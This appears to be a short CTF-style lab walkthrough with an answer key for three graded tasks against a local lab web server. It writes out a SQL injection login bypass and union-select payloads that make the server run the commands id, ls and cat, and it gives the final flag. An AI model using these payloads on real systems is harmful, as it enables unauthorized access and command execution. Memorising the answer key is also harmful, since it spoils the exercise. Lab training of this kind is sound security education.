## h 10.1 p
```bash
#Open http://192.168.100.160/ in the browser
#In the login panel, enter the following SQL Injection payload:
# " or 1=1-- x
#Submit the form to bypass login (task completes automatically)
```

## h 10.2 p
```bash
#Open http://192.168.100.160/ in the browser
#Append the following SQL Injection payload to the URL (one more 'id' column than 10.2 p):
# ?id=123 union select 'id','id','id','id'-- x
#The page displays the result of the id command (www-data)
#Submit/verify the task on the platform
```

## 10.3 p
```bash
#Open http://192.168.100.160/ in the browser
#First, list files in the current directory using the URL parameter:
# ?id=123 union select 'ls','ls','ls','ls'-- x
#Find flag3_1gafx.txt in the displayed list
#Then read the flag using:
# ?id=123 union select 'id','id','cat flag3_1gafx.txt','id'
#Copy the displayed flag and submit it on the platform
```

> **Answer:** `PJATK{commandDB_e8df1f2}`
